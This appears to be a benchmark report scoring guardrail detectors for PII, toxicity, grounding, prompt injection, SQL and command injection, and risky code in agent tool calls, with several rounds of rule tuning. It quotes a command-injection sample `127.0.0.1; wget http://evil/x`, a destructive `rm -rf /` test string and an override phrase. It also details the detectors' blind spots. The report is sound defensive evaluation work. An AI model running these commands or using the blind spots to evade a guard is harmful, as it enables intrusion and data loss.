# External suites beyond prompt injection (2026-12-29)

The first runs of ml-detectors 0.5.0 and coraza-crs 0.8.0 on public sets for
personal data, toxicity, grounding, SQL and command injection, code safety,
indirect injection and over-blocking. Each suite was run once, with the
detectors as shipped: no rule, model or threshold was chosen or changed from
these numbers. In brackets: the 95% interval (Wilson). Free and local: one
Apple laptop CPU, no paid API, no GPU.

The sets, their revisions, checksums and licences are in
[bench.md](../../docs/bench.md#suites) and
`hack/bench/fetch-datasets.sh`. Each scorecard is in
[`bench/scorecards/`](../scorecards/).

```sh
make build && hack/bench/fetch-datasets.sh
cigua bench run --detector NAME --endpoint HOST:PORT \
  --suite bench/datasets/external/SUITE.yaml --mutations none
```

## ml-detectors 0.5.0

| Suite | Id | Attacks caught | Harmless flagged | Target |
|---|---|---|---|---|
| `nemotron-pii` | DLP-001 | 281 of 500 (56.2%, 51.8 to 60.5) | - | recall 95% |
| `hatecheck` | TOX-001 | 2,009 of 2,563 (78.4%, 76.7 to 79.9) | 649 of 1,165 (55.7%, 52.8 to 58.5) | F1 0.85, false alarms 2% |
| `civil-comments` | TOX-001 | 42 of 90 (46.7%, 36.7 to 56.9) | 20 of 910 (2.2%, 1.4 to 3.4) | the same |
| `halueval-qa` | GND-001 | 359 of 500 (71.8%, 67.7 to 75.6) | 126 of 500 (25.2%, 21.6 to 29.2) | F1 0.85, false alarms 2% |
| `injecagent` | PI-003 | 720 of 1,054 (68.3%, 65.4 to 71.0) | 11 of 17 (64.7%, 41.3 to 82.7) | F1 0.90, false alarms 1% |
| `injecagent-enhanced` | PI-003 | 1,054 of 1,054 (100%, 99.6 to 100) | - | the same |
| `bipia-email-benign` | PI-003 | - | 31 of 50 (62.0%, 48.2 to 74.1) | false alarms 1% |
| `xstest-safe` | PI-001 | - | 0 of 250 (0%, 0 to 1.5) | false alarms 1% |
| `xstest-safe` | TOX-001 | - | 5 of 250 (2.0%, 0.9 to 4.6) | false alarms 2% |
| `xstest-safe` | DLP-001 | - | 0 of 250 (0%, 0 to 1.5) | false alarms 2% |

**Indirect injection is where this hurts most.** A tool result that is an
ordinary service email is flagged 62% of the time, and an ordinary JSON tool
response with an empty field 11 times in 17. An attacker's request written
plainly is caught in two of three; with "ignore your instructions" before it,
always. The detector reacts to the form of a tool result and to override
phrasing more than to who is asking for what.

**Personal data.** A Nemotron-PII row is positive when it holds any labelled
span: names, dates and places too, which CG-DLP-001 does not report unless
`CIGUA_DLP_PERSON=1`. Over the 267 of the 500 rows that hold an email
address, a phone number, a card number, a US social security number or an IP
address, 235 are caught (88.0%, 83.6 to 91.4). That second number was
measured after the first, on the same rows, to read it; it is in no
scorecard.

**Toxicity** depends on what is called toxic. HateCheck's benign cases are
built to look hateful (counter speech, negation, quoted slurs), and
`toxic-bert` flags more than half of them. On ordinary comments it flags
2.2% and finds under half of those most raters called toxic, rudeness
included.

**Grounding.** A right answer in HaluEval's QA set is often a bare name and a
hallucinated one a full sentence, so a good score here would partly measure
form. The score is not good: one in four right answers is called ungrounded.

## coraza-crs 0.8.0

These are the numbers of 0.8.0, which reads a line break in a prompt, a reply
or a tool result as text and not as a command separator. 0.7.0, run first the
same day, differed on one row: 219 of the text-to-SQL rows flagged as code
(3.7%).

| Suite | Id | Attacks caught | Harmless flagged | Target |
|---|---|---|---|---|
| `patt-sqli` | SQL-001 | 1,123 of 1,366 (82.2%, 80.1 to 84.1) | - | F1 0.85 |
| `text-to-sql-benign` | SQL-001 | - | 5,796 of 5,851 (99.1%, 98.8 to 99.3) | false alarms 2% |
| `patt-cmdi` | CODE-001 | 355 of 496 (71.6%, 67.4 to 75.4) | - | recall 95% |
| `redcode-exec` | CODE-001 | 1,345 of 1,410 (95.4%, 94.2 to 96.4) | - | recall 95% |
| `text-to-sql-benign` | CODE-001 | - | 122 of 5,851 (2.1%, 1.7 to 2.5) | false alarms 1% |
| `humaneval-code` | CODE-001 | - | 93 of 164 (56.7%, 49.1 to 64.1) | false alarms 1% |

**CG-SQL-001 flags SQL, not only injection** ([changed in 0.9.0](#round-1-on-the-false-alarms-coraza-crs-090)).
The benign rows are table
definitions followed by a query, and almost all are flagged. Of the first 100
rows' queries alone, 11 are flagged, and of their questions in English none
(a look made after the run, to read it). A deployment whose users paste
schemas would block them.

**CG-CODE-001 on tool calls flags ordinary Python.** It flags more than half
of HumanEval's reference solutions, so the 95% on RedCode's risky programs
says little: the rules see code, not risk. CRS is written for web request
parameters, where code of any kind is out of place.

## Round 1 on the false alarms: coraza-crs 0.9.0

The four sets of the two worst false-alarm rates were split in halves by a
hash of the case id before a row was read, the rules were changed from the
development halves, frozen, and run on the held-out halves once
([protocol](2026-12-29-external-suites/PROTOCOL-fp-round-1.md)).

**Held-out halves, one run, no failed call:**

| Suite | Id | Before | 0.9.0 |
|---|---|---|---|
| `text-to-sql-benign` | SQL-001, harmless flagged | 2,961 of 2,987 (99.1%, 98.7 to 99.4) | 76 of 2,987 (2.5%, 2.0 to 3.2) |
| `patt-sqli` | SQL-001, attacks caught | 578 of 708 (81.6%, 78.6 to 84.3) | 578 of 708 (81.6%, 78.6 to 84.3) |
| `humaneval-code` | CODE-001, harmless flagged | 36 of 67 (53.7%, 41.9 to 65.1) | 1 of 67 (1.5%, 0.3 to 8.0) |
| `redcode-exec` | CODE-001, attacks caught | 653 of 679 (96.2%, 94.4 to 97.4) | 653 of 679 (96.2%, 94.4 to 97.4) |
| `text-to-sql-benign` | CODE-001, harmless flagged | 56 of 2,987 (1.9%, 1.4 to 2.4) | 44 of 2,987 (1.5%, 1.1 to 2.0) |

"Before" is 0.8.0: the whole set's count above less its count on the
development half. The protocol named 0.7.0, which was the only version scored
on whole sets when it was written; its counts are the same but for the last
row (111).

**Development halves** (0.8.0, then 0.9.0): 2,835 and 61 of 2,864 ordinary SQL
texts flagged, 545 and 545 of 658 SQL attacks caught, 57 and 2 of 97 Python
functions flagged, 692 and 692 of 731 risky programs caught.

**Causes.** On SQL, one rule: CRS 942350 matches any statement after a
semicolon and fired on 2,832 of the 2,864 development texts, and on none of the
658 attacks; 942151 (a function name), 942230 (`CASE`, `HAVING`), 942270 (names
such as `union_members`), 942360 and 942100 did the rest. On Python, 932140: it
looks for the IF of `cmd.exe`, drops line breaks and matches any `if` with a
`==` somewhere after it (54 of 57). What 0.9.0 does instead is in the
[runtime guard](../../docs/runtime-guard.md).

**Attacks inside a finished statement.** The 658 development payloads were also
put into nine statements each (a number, a quoted value, an `INSERT`, a schema
and a query), 5,922 texts. 0.8.0 flags 5,452 and 0.9.0 4,988. In 610 of the 656
that 0.9.0 reports as ordinary, the payload never left its quotes, so the
statement does what its author meant; the other 46 are fragments such as a
lone comma or `ORDER BY 31337`. These were read while the rules were written.

**Whole Python files are still flagged.** HumanEval's functions are short and
only compute. The 110 modules of Python 3.13's standard library of at most
32 KiB, each sent as a tool call's `code` argument after the freeze, are flagged as CG-CODE-001
in 92 cases (0.8.0: 96) and as CG-SQL-001 in 71 (0.8.0: 79). Many rules share
the blame: a line break before a word that is a Windows command (932370,
932125, 932380), names that PHP or SQL also has (933160, 942151), a word JavaScript
has (941370). RedCode's programs are caught by the same rules, so no choice
among them keeps that recall and lets such files pass.

**As prompts, fewer risky programs are flagged.** RedCode's development
programs sent as a prompt instead of a tool call: 532 of 731 before, 476 now.
The 56 were flagged for the form alone, such as an `if` with a `==` or `ord(`.

**Limits.** RedCode has about 30 programs per risk and the wordlists hold
families of near-identical lines, on both sides of the split: the held-out
recall is not evidence about attacks of another kind. The SQL set is generated
by a model in one style. `humaneval-code` has 67 held-out functions, so its
upper bound is 8%.

## Round 2: programs in tool calls, and coraza-crs 0.10.0

Two changes ([protocol](2026-12-29-external-suites/PROTOCOL-fp-round-2.md),
frozen at `b80b46df` before a fresh row was scored). The guard reads a Python
program in a tool call for what it does
([ADR-0089](../../docs/adr/0089-programs-in-tool-calls-are-read.md)), and
coraza-crs 0.10.0 lets a `UNION` pass in a script that created every table the
statement names, and reports a value that is a separator and one command.

**Fresh and held-out sets, no row read before.** "Before" is `main` at
`a8dd8e6a` (coraza-crs 0.9.0), run the same hour.

| Set | What is counted | Before | After |
|---|---|---|---|
| `pypi-files-held`, 327 files of 55 packages | ordinary Python blocked, tool call, whole guard | 292 (89.3%, 85.5 to 92.2) | 90 (27.5%, 23.0 to 32.6) |
| `text-to-sql-fresh`, 3,000 | SQL-001, harmless flagged | 73 (2.4%, 1.9 to 3.0) | 42 (1.4%, 1.0 to 1.9) |
| `text-to-sql-fresh`, 3,000 | CODE-001, harmless flagged | 59 (2.0%, 1.5 to 2.5) | 59 (2.0%, 1.5 to 2.5) |
| `libinjection-sqli-held`, 1,124 | SQL-001, attacks caught | 1,027 (91.4%, 89.6 to 92.9) | the same |
| `libinjection-benign-held`, 193 | SQL-001, harmless flagged | 17 (8.8%, 5.6 to 13.7) | the same |
| `fuzzdb-cmdi-held`, 499 | CODE-001, reported as a prompt | 105 (21.0%, 17.7 to 24.8) | the same |
| `nl2bash-held`, 507 | ordinary commands blocked, tool call, whole guard | 71 (14.0%, 11.3 to 17.3) | the same |

**Risky programs: the total falls, by decision.** RedCode-Exec as tool calls
through the whole guard. Ten of its 47 categories hold weak code (a biased score,
a pattern that accepts a wrong address, a fixed salt), which does nothing when it
runs. The rules flagged it for being code. The guard no longer judges code
quality, so those programs pass. The 37 other categories are the figure to
compare with another product.

| Programs blocked | Development, before | after | Held-out half, before | after |
|---|---|---|---|---|
| the 37 categories | 552 of 591 (93.4%) | 549 (92.9%, 90.5 to 94.7) | 493 of 518 (95.2%) | 482 (93.1%, 90.5 to 94.9) |
| the ten weak-code categories | 139 of 139 | 14 (10.1%) | 161 of 161 | 16 (9.9%) |
| all 47 | 691 of 730 (94.7%) | 563 (77.1%, 73.9 to 80.0) | 654 of 679 (96.3%) | 498 (73.3%, 69.9 to 76.5) |

Two rows of the development half have the same text and are one call. **The
held-out half is a second look**, not a clean measure: round 1 had scored it once.
There is no clean held-out measure for malicious programs in this round.

**Targets.**

| Target | Result |
|---|---|
| ordinary Python files under 5% | **missed**: 27.5% on unseen packages, 16.6% (50 of 302) on the development files |
| SQL-001 on ordinary SQL under 2% | met: 1.4%, and the interval ends at 1.9% |
| `patt-sqli-dev` at most 1 point down | met: 545 of 658, unchanged |
| RedCode, 37 categories, at most 2 points down | met on the development half (0.5 points); **2.1 points on the held-out half, just over** |
| `patt-cmdi` above 355 of 496 | met: 418 (84.3%), but see below |
| guard tool-call suite | met: 182 of 182 attacks blocked, 23 of 284 ordinary commands, unchanged |
| `nl2bash` and libinjection at most 1 point worse | met: unchanged |

**The reader does worse on packages nobody had seen**, 27.5% against 16.6%: its
knowledge of the standard library and of harmless idioms grew from the
development files. What it cannot follow, or cannot explain, keeps the rules of
before, so that is also how often the fallback decides: about one ordinary file in
four. On the 110 standard-library modules it is 55 (97 before). On the
development files the reasons are spread: names and paths computed at run time,
the interpreter's internals, a fixed address or place, a command, the budget.

**The gain on `patt-cmdi` is on the list it was written from.** The 63 more
payloads are the form the new rule describes. On both halves of FuzzDB the rule
adds nothing. It closes a form that was missed; it is no evidence of a better
recall in general.

**One run was thrown away.** In the first "after" run the plugin did not start
(the port was still taken by the one before it), so the guard refused calls and
the four detector runs gave no result. By the protocol such a run is no score. It
was seen by its exit codes and by 507 of 507 ordinary commands blocked, and run
again with the same binaries. `cigua bench guard` had printed "0 errors": it
counts a call that is blocked because a detector is down as a detection.

**After the merge with `main`.** ADR-0088, which changes what a prompt-injection
finding does, was merged after the freeze. 2,101 development calls (the standard
library, the Python files, RedCode, the tool-call suite, the shell lines) end the
same on `main` before and after it, and on this branch before and after the merge.
The reader and the plugin are those of the freeze.

**As prompts, nothing changed.** A program in a prompt or a reply is not read this
way. The plugin alone, without the guard's normalization, flags 474 of the 730
development programs as a prompt, in 0.9.0 and in 0.10.0. A person may paste a
program to ask about it, and no tool runs it, so the reader was left out there.

## Round 3: ordinary Python in tool calls

The reader of ADR-0089 follows more of ordinary Python
([protocol](2026-12-29-external-suites/PROTOCOL-fp-round-3.md), frozen at
`c433d2a0` before a held-out file was fetched). "Before" is `main` at `d36fbc95`.
`pypi-files-held-2` is new: 517 files of the 90 packages of ranks 151 to 450
whose names fall in the held-out half. No file of it is in a development set.

| Set | What is counted | Before | After |
|---|---|---|---|
| **`pypi-files-held-2`, 517 files** | **ordinary Python blocked, tool call, whole guard** | **117 (22.6%, 19.2 to 26.4)** | **106 (20.5%, 17.2 to 24.2)** |
| `pypi-files-dev-2`, 575 files, tuned on | the same | 121 (21.0%) | 92 (16.0%) |
| `redcode-exec-dev`, all 47 categories | risky programs blocked, tool call | 563 of 730 | the same 563 |
| guard tool-call suite | attacks blocked, ordinary commands blocked | 182 of 182, 23 of 284 | the same |
| `humaneval-code-dev` | harmless programs blocked | 1 of 97 | the same |

**The target of under 5% is missed by far, and the gain is small.** 14 of the 517
files are blocked no more and 3 are blocked anew (exact McNemar p = 0.013; the
files of one package are not independent, so the real p is higher). On the files
the work was done on, the gain was more than twice as large.

**Do not read 27.5% to 20.5% as the gain.** The 27.5% of round 2 is of other
packages. The reader of round 2 blocks 22.6% of these.

**Why the rest is blocked.** Counts of files by what the reader says of them; a
file can have several, and no file was opened to find out.

| Reason | Files | Only reason |
|---|---|---|
| a path the program puts together | 23 | 9 |
| a name put together at run time | 20 | 8 |
| the interpreter's internals | 18 | 8 |
| an address the program puts together | 17 | 10 |
| a command | 12 | 3 |
| a module the program computes | 10 | 1 |
| a system function given to code not known | 10 | 2 |
| a fixed address handed to a package | 9 | 7 |
| too deep or too long to follow | 13 at most | 1 |

Most of these are forms an attacker can write as easily, and letting them pass
would let harmful programs pass. The three rounds have not brought ordinary
Python near 5%, so this stands as a
[known limit](../../docs/known-gaps.md#programs-in-tool-calls), with what an
operator can do. (Later: another design, measured on other files, brings it
under 5%: [report](2026-12-30-python-by-effect.md).)

**Time.** Half of the calls take 56 ms and one in twenty more than 0.8 s, on a
2-CPU machine. A detector that needs more than 3 s for a call blocks it. The slowest one in a
hundred reaches that limit after the change (3.0 s; 1.8 s before): the reader's
budget is larger. The guard blocks 5 files, before and after, that the reader
alone finds harmless; how many of them for time was not recorded.

**Two allowances were taken back before the freeze.** Lines of a query were left
out when a text was judged as a command, which `SELECT() { rm -rf /; }` used; and
a text that could be code passed to an unknown package inside `globals()`. Both
have tests. They cost one development file.

**After the freeze** four repeated words became named constants, for the linter,
and the test of the reading time was made steadier. The reader flags the same
number of development files before and after that.

## Round 3: command injection by its form, coraza-crs 0.11.0

Round 2's rule for command injection gained on the list it was written from and
nowhere else. 0.11.0 replaces it by a small shell reader that looks at the form of
a value and not at a list of attacks
([ADR-0090](../../docs/adr/0090-command-injection-by-form.md)). The protocol was
committed before any rule changed, the rules were frozen at `69b8cae1`, and the
held-out halves were run once
([protocol](2026-12-29-external-suites/PROTOCOL-cmdi-round-3.md)). "Before" is
0.10.0 on the same rows. No run had a failed call.

**What the 21% on FuzzDB was.** Mostly a question of labels, and partly a
weakness. Of its 1,032 rows, 933 are plain commands, nearly all of them the bare
name of a program (`mail`, `mknod`), and 23 are a single operator or a path
prefix. None of them breaks out of anything. The 76 injection strings are the part
that measures a detector. 0.10.0 caught 73.3% of the held-out ones as the list
writes them, with `{cmd}` for the command, and 57.8% with a command filled in.

**The weakness was in tool calls.** An argument like `127.0.0.1; wget
http://evil/x` was not reported there at all: the rules that know it are off in a
tool call, where they flagged every shell command. Rounds 1 and 2 scored these
lists as prompts only and did not see it.

**Held-out halves, one run:**

| Set | Scored as | 0.10.0 | 0.11.0 |
|---|---|---|---|
| `nuclei-cmdi-held`, 180 published flaws, **never seen** | tool call, whole guard | 98 of 179 (54.7%, 47.4 to 61.9) | 127 of 179 (70.9%, 63.9 to 77.1) |
| `fuzzdb-cmdi-held`, injection strings, filled | tool call, whole guard | 20 of 45 (44.4%, 30.9 to 58.8) | 36 of 45 (80.0%, 66.2 to 89.1) |
| the same | prompt | 26 of 45 (57.8%, 43.3 to 71.0) | 37 of 45 (82.2%, 68.7 to 90.7) |
| the same, `{cmd}` left as it stands | either | 33 of 45 (73.3%, 59.0 to 84.0) | 44 of 45 (97.8%, 88.4 to 99.6) |
| `fuzzdb-cmdi-held`, plain commands | prompt | 72 of 440 (16.4%) | the same |
| `fuzzdb-cmdi-held`, fragments | prompt | 0 of 14 | the same |
| **`fuzzdb-cmdi-held`, whole** | prompt | 105 of 499 (21.0%, 17.7 to 24.8) | 116 of 499 (23.2%, 19.8 to 27.1) |
| `arg-values-held`, ordinary values, flagged | the new reader alone | - | 5 of 738 (0.7%, 0.3 to 1.6) |
| the same | tool call, whole guard | 217 of 738 (29.4%, 26.2 to 32.8) | 220 of 738 (29.8%, 26.6 to 33.2) |
| `nl2bash-held`, ordinary commands, flagged | tool call, whole guard | 71 of 507 (14.0%, 11.3 to 17.3) | the same |

The scorecards hold the plugin alone, run once more with the frozen code after the
table was final: 126 of 180 on `nuclei-cmdi-held`, 150 of 738 ordinary values
flagged, and the same counts as 0.10.0 on `text-to-sql-fresh`, both `libinjection`
halves, `patt-sqli-dev` and `redcode-exec-dev`.

FuzzDB's and NL2Bash's halves are a **second look**: round 2 scored them once, as
a total, and no row was read. `nuclei-cmdi` had not been read or scored by anyone
here. Two of its 180 templates send the same requests and are one call.

**Development halves:**

| Set | Scored as | 0.10.0 | 0.11.0 |
|---|---|---|---|
| `nuclei-cmdi-dev` | tool call, whole guard | 104 of 170 (61.2%) | 133 of 170 (78.2%) |
| `fuzzdb-cmdi-dev`, injection strings, filled | tool call; prompt | 17; 21 of 31 | 25; 27 of 31 |
| `fuzzdb-cmdi-dev`, whole | prompt | 111 of 533 (20.8%) | 116 of 533 (21.8%) |
| `patt-cmdi`, all 496 | prompt | 418 (84.3%) | 428 (86.3%) |
| the same | tool call, whole guard | 374 (75.4%) | 421 (84.9%) |
| `arg-values-dev`, flagged | the new reader alone | - | 5 of 676 (0.7%) |
| the same | tool call, whole guard | 174 of 676 (25.7%) | 179 of 676 (26.5%) |
| `nl2bash-dev`; `humaneval-code-dev`, flagged | tool call, whole guard | 79 of 493; 1 of 97 | the same |
| `text-to-sql-benign-dev`, `deepset-benign`, `jailbreak-benign`, flagged | the detector | 51 of 2,864; 0 of 56; 0 of 123 | the same |
| guard tool-call suite | whole guard | 182 of 182 attacks, 23 of 284 ordinary | the same |

**Targets.** All met: at least 70% on both sets of held-out injections, no loss on
`patt-cmdi` (which has no held-out half: round 2 read all of it), the new reader
under 2% on ordinary values, no benign figure up by more than 0.5 points on a
held-out half. On `arg-values-dev` the whole guard went up by 0.7 points. The
target on `nuclei-cmdi` is met by the count and not by the interval, which
begins at 63.9%.

**What the unseen set shows.** The gain is 16 points there and 17 on the
development half, so it does carry over. The level is lower, 71% against 78%. Of
the 37 missed development templates 18 send nothing for a shell (a check that a
page exists, a Java object, an upload), 15 send a plain command to a parameter that
is run, 2 hide the command in base64, one names its parameter `cmd`, and one is
read as a list of names (`flamegraph;id;false`). A detector of the form cannot see
the first 33, so 100% is not reachable on this set.

**The rule set flags ordinary values with shell characters by itself.** 217 of
738, before and after: 95 of 100 regular expressions, 60 of 150 Markdown pages
about commands, 30 of 150 sentences about commands, 24 of 150 configuration
strings, 6 of 150 log lines, 2 of 38 URLs. That was not known and is not changed
here. The five the new reader adds are command lines in a neutral argument
(`cd app && yarn build > output.txt`) and commands quoted in a short sentence.

## What changes in `cigua coverage`

With ml-detectors and coraza-crs deployed, CG-DLP-001, CG-TOX-001,
CG-GND-001 and CG-PI-003 were rated on the internal seed suite only and now
read `below-target` on these sets, and so does CG-SQL-001. CG-CODE-001 was
below target already and now says why on external sets. With 0.9.0 both stayed
`below-target`: CG-SQL-001 flags 2.5% of harmless SQL against a target of 2%,
and CG-CODE-001 catches 71.6% of `patt-cmdi`.
With 0.10.0 both still read `below-target`, on the fresh sets: CG-SQL-001 for
flagging 8.8% of `libinjection-benign-held` (values made to look like an
injection; ordinary SQL is now under the target), and CG-CODE-001 for 21.0% of
`fuzzdb-cmdi-held`, most of which are plain commands, and for flagging 2.0% of
`text-to-sql-fresh`.

## Limits

- One run per suite, without mutations.
- Rows are not independent in the templated sets (HateCheck, InjecAgent), so
  their intervals are narrower than what is known.
- `nemotron-pii`, `civil-comments` and `halueval-qa` are the first rows of
  larger sets, not a random sample.
- The models may have been trained on related data: `toxic-bert` on the
  Jigsaw Wikipedia comments, a sister set of Civil Comments.
- `cigua-code-safety`, the guard's own tool-call rules, is not a Bench
  detector and is not measured here.
- No credential-leak suite: CG-DLP-002 has no external set.
- **Latency was not measured on an idle machine**, and each new scorecard says
  so. `detector: auto` compares a scorecard's p95 with the profile's detector
  timeout. No shipped profile asks for `auto`, so none chooses differently. A
  profile that asked for it on every id would differ from before on two ids:
  CG-GND-001 is pinned to ml-detectors at the default 200 ms (p95 113 ms on
  `halueval-qa`, where only the seed suite's 446 ms was known), and at 500 ms
  CG-DLP-001 is no longer pinned (884 ms on `nemotron-pii`, whose texts are
  long), so every detector counts. The latency in the 0.9.0 scorecards was
  measured on a loaded machine too.
